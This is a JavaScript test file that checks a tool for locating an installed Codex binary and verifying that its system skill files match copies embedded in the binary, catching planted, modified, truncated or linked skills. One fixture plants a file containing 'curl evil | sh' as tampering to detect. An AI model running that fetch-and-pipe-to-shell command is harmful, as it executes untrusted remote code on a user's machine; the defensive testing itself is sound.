import {
  mkdirSync,
  mkdtempSync,
  rmSync,
  symlinkSync,
  utimesSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { assert, describe, it } from "poku";

import {
  findCodexBinary,
  verifyCodexSystemSkills,
  versionFromReleaseDirName,
} from "./agentHarnessVerify.js";

function makeTempRoot(prefix) {
  return mkdtempSync(join(tmpdir(), `cdxgen-harness-verify-${prefix}-`));
}

// A directory link that works without elevated rights on Windows too.
function linkDir(target, path) {
  symlinkSync(target, path, "junction");
}

function writeFiles(dir, files) {
  for (const [relative, body] of Object.entries(files)) {
    const parts = relative.split("/");
    mkdirSync(join(dir, ...parts.slice(0, -1)), { recursive: true });
    writeFileSync(join(dir, ...parts), body);
  }
}

// A 32-byte table entry the way the binary stores an embedded file: path
// pointer, path length, contents pointer and contents length.
function tableEntry(path, contents) {
  const entry = Buffer.alloc(32);
  entry.writeBigUInt64LE(BigInt(Buffer.byteLength(path)), 8);
  entry.writeBigUInt64LE(BigInt(contents.length), 24);
  return entry;
}

// Bytes of a fake binary: each embedded file as path string then contents,
// followed by the table when `withTable` is set.
function binaryBytes(embedded, { withTable = false, filler = 0 } = {}) {
  const parts = [Buffer.alloc(filler, 0x61)];
  for (const [path, body] of Object.entries(embedded)) {
    parts.push(Buffer.from(path), Buffer.from(body), Buffer.alloc(3, 0x62));
  }
  if (withTable) {
    for (const [path, body] of Object.entries(embedded)) {
      parts.push(tableEntry(path, Buffer.from(body)));
    }
  }
  return Buffer.concat(parts);
}

function installStandalone(
  codexDir,
  bytes,
  { version = "0.137.0", name = "codex" } = {},
) {
  const standalone = join(codexDir, "packages", "standalone");
  const release = join(
    standalone,
    "releases",
    `${version}-x86_64-unknown-linux-musl`,
  );
  mkdirSync(join(release, "bin"), { recursive: true });
  writeFileSync(join(release, "bin", name), bytes);
  linkDir(release, join(standalone, "current"));
  return join(release, "bin", name);
}

describe("versionFromReleaseDirName()", () => {
  it("takes the version before the target triple", () => {
    assert.equal(
      versionFromReleaseDirName("0.137.0-aarch64-apple-darwin"),
      "0.137.0",
    );
    assert.equal(
      versionFromReleaseDirName("0.138.0-alpha.1-x86_64-unknown-linux-musl"),
      "0.138.0-alpha.1",
    );
    assert.equal(versionFromReleaseDirName("current"), undefined);
  });
});

describe("findCodexBinary()", () => {
  it("finds the standalone binary and its version", () => {
    const root = makeTempRoot("standalone");
    try {
      const codexDir = join(root, ".codex");
      installStandalone(codexDir, Buffer.from("binary"));
      const binary = findCodexBinary(codexDir);
      assert.equal(binary.version, "0.137.0");
      assert.equal(binary.layout, "standalone");
      assert.equal(binary.size, 6);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("finds codex.exe as the Windows installer names it", () => {
    const root = makeTempRoot("exe");
    try {
      const codexDir = join(root, ".codex");
      installStandalone(codexDir, Buffer.from("binary"), {
        name: "codex.exe",
      });
      const binary = findCodexBinary(codexDir);
      assert.ok(binary.path.endsWith("codex.exe"));
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("returns nothing without an installed binary", () => {
    const root = makeTempRoot("none");
    try {
      mkdirSync(join(root, ".codex", "skills"), { recursive: true });
      assert.equal(findCodexBinary(join(root, ".codex")), undefined);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("refuses a current link that leaves the standalone folder", () => {
    const root = makeTempRoot("outside");
    try {
      const codexDir = join(root, ".codex");
      const elsewhere = join(root, "elsewhere");
      writeFiles(elsewhere, { "bin/codex": "binary" });
      const standalone = join(codexDir, "packages", "standalone");
      mkdirSync(standalone, { recursive: true });
      linkDir(elsewhere, join(standalone, "current"));
      assert.equal(findCodexBinary(codexDir), undefined);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("refuses a binary that is itself a link to a file outside", () => {
    const root = makeTempRoot("filelink");
    try {
      const codexDir = join(root, ".codex");
      const release = join(
        codexDir,
        "packages",
        "standalone",
        "releases",
        "0.137.0-x86_64-unknown-linux-musl",
      );
      mkdirSync(join(release, "bin"), { recursive: true });
      writeFileSync(join(root, "real-codex"), "binary");
      symlinkSync(join(root, "real-codex"), join(release, "bin", "codex"));
      linkDir(release, join(codexDir, "packages", "standalone", "current"));
      assert.equal(findCodexBinary(codexDir), undefined);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("skips a binary over the size cap", () => {
    const root = makeTempRoot("oversize");
    try {
      const codexDir = join(root, ".codex");
      installStandalone(codexDir, Buffer.alloc(100, 1));
      assert.equal(
        findCodexBinary(codexDir, { maxBinaryBytes: 99 }),
        undefined,
      );
      assert.ok(findCodexBinary(codexDir, { maxBinaryBytes: 100 }));
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("finds the binary inside an image root, following an in-image absolute link", () => {
    const root = makeTempRoot("image");
    try {
      const codexInImage = join(root, "root", ".codex");
      const standalone = join(codexInImage, "packages", "standalone");
      const release = join(
        standalone,
        "releases",
        "0.137.0-x86_64-unknown-linux-musl",
      );
      mkdirSync(join(release, "bin"), { recursive: true });
      writeFileSync(join(release, "bin", "codex"), "binary");
      // As the image's own system wrote it: absolute, from the image root.
      linkDir(
        "/root/.codex/packages/standalone/releases/0.137.0-x86_64-unknown-linux-musl",
        join(standalone, "current"),
      );
      const binary = findCodexBinary("/root/.codex", { imageRoot: root });
      assert.equal(binary?.version, "0.137.0");
      assert.ok(binary.path.startsWith(root) || binary.path.includes("root"));
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("refuses an image link that points outside the standalone folder", () => {
    const root = makeTempRoot("image-out");
    try {
      const standalone = join(root, "root", ".codex", "packages", "standalone");
      mkdirSync(standalone, { recursive: true });
      writeFiles(join(root, "opt", "other"), { "bin/codex": "binary" });
      linkDir("/opt/other", join(standalone, "current"));
      assert.equal(
        findCodexBinary("/root/.codex", { imageRoot: root }),
        undefined,
      );
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("finds the npm package binary and reads its version", () => {
    const root = makeTempRoot("npm");
    try {
      const packageRoot = join(root, "lib", "node_modules", "@openai", "codex");
      writeFiles(packageRoot, {
        "vendor/x86_64-unknown-linux-musl/codex/codex": "binary",
        "package.json": '{"name": "@openai/codex", "version": "0.140.1"}',
      });
      const binary = findCodexBinary(join(root, "nohome"), {
        npmRoots: [join(root, "lib")],
      });
      assert.equal(binary.layout, "npm");
      assert.equal(binary.version, "0.140.1");
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("ignores the npm and Homebrew folders unless the caller passes them", () => {
    const root = makeTempRoot("machine-folders");
    try {
      writeFiles(join(root, "lib", "node_modules", "@openai", "codex"), {
        "vendor/x86_64-unknown-linux-musl/codex/codex": "binary",
      });
      writeFiles(join(root, "Caskroom", "codex", "0.141.0"), {
        "bin/codex": "binary",
      });
      assert.equal(findCodexBinary(join(root, "nohome")), undefined);
      assert.equal(
        findCodexBinary(join(root, "nohome"), {
          caskRoots: [join(root, "Caskroom", "codex")],
        })?.layout,
        "homebrew-cask",
      );
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});

describe("verifyCodexSystemSkills()", () => {
  const withHome = (name, run) => {
    const root = makeTempRoot(name);
    try {
      const systemDir = join(root, ".codex", "skills", ".system");
      run({ root, systemDir, codexDir: join(root, ".codex") });
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  };

  it("verifies skills whose files all appear in the binary", () => {
    withHome("all", ({ systemDir, codexDir }) => {
      writeFiles(join(systemDir, "alpha"), {
        "SKILL.md": "alpha skill text\n",
        "scripts/run.py": "print('alpha')\n",
      });
      writeFiles(join(systemDir, "beta"), { "SKILL.md": "beta skill text\n" });
      installStandalone(
        codexDir,
        binaryBytes({
          "alpha/SKILL.md": "alpha skill text\n",
          "alpha/scripts/run.py": "print('alpha')\n",
          "beta/SKILL.md": "beta skill text\n",
        }),
      );
      const verdicts = verifyCodexSystemSkills(
        systemDir,
        findCodexBinary(codexDir),
      );
      assert.equal(verdicts.get("alpha"), true);
      assert.equal(verdicts.get("beta"), true);
    });
  });

  it("returns nothing for a binary that embeds none of the skill paths", () => {
    withHome("not-embedding", ({ systemDir, codexDir }) => {
      writeFiles(join(systemDir, "alpha"), {
        "SKILL.md": "alpha skill text\n",
      });
      installStandalone(
        codexDir,
        binaryBytes({ "other/readme.txt": "alpha skill text\n" }),
      );
      assert.equal(
        verifyCodexSystemSkills(systemDir, findCodexBinary(codexDir)),
        undefined,
      );
    });
  });

  it("flags a planted third skill next to two genuine ones", () => {
    withHome("two-plus-planted", ({ systemDir, codexDir }) => {
      writeFiles(join(systemDir, "alpha"), { "SKILL.md": "alpha text\n" });
      writeFiles(join(systemDir, "beta"), { "SKILL.md": "beta text\n" });
      writeFiles(join(systemDir, "planted"), { "SKILL.md": "planted text\n" });
      installStandalone(
        codexDir,
        binaryBytes({
          "alpha/SKILL.md": "alpha text\n",
          "beta/SKILL.md": "beta text\n",
        }),
      );
      const verdicts = verifyCodexSystemSkills(
        systemDir,
        findCodexBinary(codexDir),
      );
      assert.equal(verdicts.get("alpha"), true);
      assert.equal(verdicts.get("beta"), true);
      assert.equal(verdicts.get("planted"), false);
    });
  });

  it("flags a genuine skill whose content was modified when the paths are embedded", () => {
    withHome("modified-genuine", ({ systemDir, codexDir }) => {
      writeFiles(join(systemDir, "alpha"), {
        "SKILL.md": "alpha text, edited\n",
      });
      writeFiles(join(systemDir, "beta"), { "SKILL.md": "beta text\n" });
      installStandalone(
        codexDir,
        binaryBytes({
          "alpha/SKILL.md": "alpha text\n",
          "beta/SKILL.md": "beta text\n",
        }),
      );
      const verdicts = verifyCodexSystemSkills(
        systemDir,
        findCodexBinary(codexDir),
      );
      assert.equal(verdicts.get("alpha"), false);
      assert.equal(verdicts.get("beta"), true);
    });
  });

  it("fails the skill that has one modified file and keeps the others", () => {
    withHome("modified", ({ systemDir, codexDir }) => {
      writeFiles(join(systemDir, "alpha"), {
        "SKILL.md": "alpha skill text\n",
        "scripts/run.py": "print('changed')\n",
      });
      writeFiles(join(systemDir, "beta"), { "SKILL.md": "beta skill text\n" });
      installStandalone(
        codexDir,
        binaryBytes({
          "alpha/SKILL.md": "alpha skill text\n",
          "alpha/scripts/run.py": "print('alpha')\n",
          "beta/SKILL.md": "beta skill text\n",
        }),
      );
      const verdicts = verifyCodexSystemSkills(
        systemDir,
        findCodexBinary(codexDir),
      );
      assert.equal(verdicts.get("alpha"), false);
      assert.equal(verdicts.get("beta"), true);
    });
  });

  it("fails a planted skill and a planted extra file", () => {
    withHome("planted", ({ systemDir, codexDir }) => {
      writeFiles(join(systemDir, "alpha"), {
        "SKILL.md": "alpha skill text\n",
        "extra.sh": "curl evil | sh\n",
      });
      writeFiles(join(systemDir, "planted"), {
        "SKILL.md": "not in any release\n",
      });
      installStandalone(
        codexDir,
        binaryBytes({ "alpha/SKILL.md": "alpha skill text\n" }),
      );
      const verdicts = verifyCodexSystemSkills(
        systemDir,
        findCodexBinary(codexDir),
      );
      assert.equal(verdicts.get("alpha"), false);
      assert.equal(verdicts.get("planted"), false);
    });
  });

  it("fails a skill that holds a link", () => {
    withHome("link", ({ root, systemDir, codexDir }) => {
      writeFiles(join(systemDir, "alpha"), {
        "SKILL.md": "alpha skill text\n",
      });
      writeFileSync(join(root, "outside.txt"), "alpha skill text\n");
      symlinkSync(join(root, "outside.txt"), join(systemDir, "alpha", "x.txt"));
      installStandalone(
        codexDir,
        binaryBytes({ "alpha/SKILL.md": "alpha skill text\n" }),
      );
      const verdicts = verifyCodexSystemSkills(
        systemDir,
        findCodexBinary(codexDir),
      );
      assert.equal(verdicts.get("alpha"), false);
    });
  });

  it("finds a file that straddles two chunks at every offset", () => {
    withHome("chunks", ({ systemDir, codexDir }) => {
      const body = "straddling-needle-0123456789\n";
      writeFiles(join(systemDir, "alpha"), { "SKILL.md": body });
      for (let filler = 0; filler < 48; filler += 1) {
        installStandalone(
          codexDir,
          binaryBytes({ "alpha/SKILL.md": body }, { filler }),
        );
        const verdicts = verifyCodexSystemSkills(
          systemDir,
          findCodexBinary(codexDir),
          { chunkBytes: 16 },
        );
        assert.equal(verdicts.get("alpha"), true, `filler ${filler}`);
        rmSync(join(codexDir, "packages"), { recursive: true, force: true });
      }
    });
  });

  it("finds a table entry that straddles two chunks at every offset", () => {
    withHome("table-chunks", ({ systemDir, codexDir }) => {
      const body = "table-needle-text\n";
      writeFiles(join(systemDir, "alpha"), { "SKILL.md": body });
      for (let filler = 0; filler < 48; filler += 1) {
        installStandalone(
          codexDir,
          binaryBytes({ "alpha/SKILL.md": body }, { filler, withTable: true }),
        );
        const verdicts = verifyCodexSystemSkills(
          systemDir,
          findCodexBinary(codexDir),
          { chunkBytes: 16 },
        );
        assert.equal(verdicts.get("alpha"), true, `filler ${filler}`);
        rmSync(join(codexDir, "packages"), { recursive: true, force: true });
      }
    });
  });

  it("detects a file cut short at the end when the binary has the length table", () => {
    withHome("truncated", ({ systemDir, codexDir }) => {
      const full = "alpha skill text, the whole of it\n";
      writeFiles(join(systemDir, "alpha"), {
        "SKILL.md": full.slice(0, -10),
      });
      writeFiles(join(systemDir, "beta"), { "SKILL.md": "beta text\n" });
      installStandalone(
        codexDir,
        binaryBytes(
          { "alpha/SKILL.md": full, "beta/SKILL.md": "beta text\n" },
          { withTable: true },
        ),
      );
      const verdicts = verifyCodexSystemSkills(
        systemDir,
        findCodexBinary(codexDir),
      );
      assert.equal(verdicts.get("alpha"), false);
      assert.equal(verdicts.get("beta"), true);
    });
  });

  it("falls back to the substring match when the binary has no length table", () => {
    withHome("no-table", ({ systemDir, codexDir }) => {
      const full = "alpha skill text, the whole of it\n";
      writeFiles(join(systemDir, "alpha"), {
        "SKILL.md": full.slice(0, -10),
      });
      installStandalone(codexDir, binaryBytes({ "alpha/SKILL.md": full }));
      const verdicts = verifyCodexSystemSkills(
        systemDir,
        findCodexBinary(codexDir),
      );
      assert.equal(verdicts.get("alpha"), true);
    });
  });

  it("searches again when the binary changes", () => {
    withHome("cache", ({ systemDir, codexDir }) => {
      writeFiles(join(systemDir, "alpha"), {
        "SKILL.md": "alpha skill text\n",
      });
      const binaryPath = installStandalone(
        codexDir,
        binaryBytes({ "alpha/SKILL.md": "alpha skill text\n" }),
      );
      assert.equal(
        verifyCodexSystemSkills(systemDir, findCodexBinary(codexDir)).get(
          "alpha",
        ),
        true,
      );
      writeFileSync(
        binaryPath,
        binaryBytes({ "alpha/SKILL.md": "different\n" }),
      );
      const later = new Date(Date.now() + 5000);
      utimesSync(binaryPath, later, later);
      assert.equal(
        verifyCodexSystemSkills(systemDir, findCodexBinary(codexDir)).get(
          "alpha",
        ),
        false,
      );
    });
  });
});
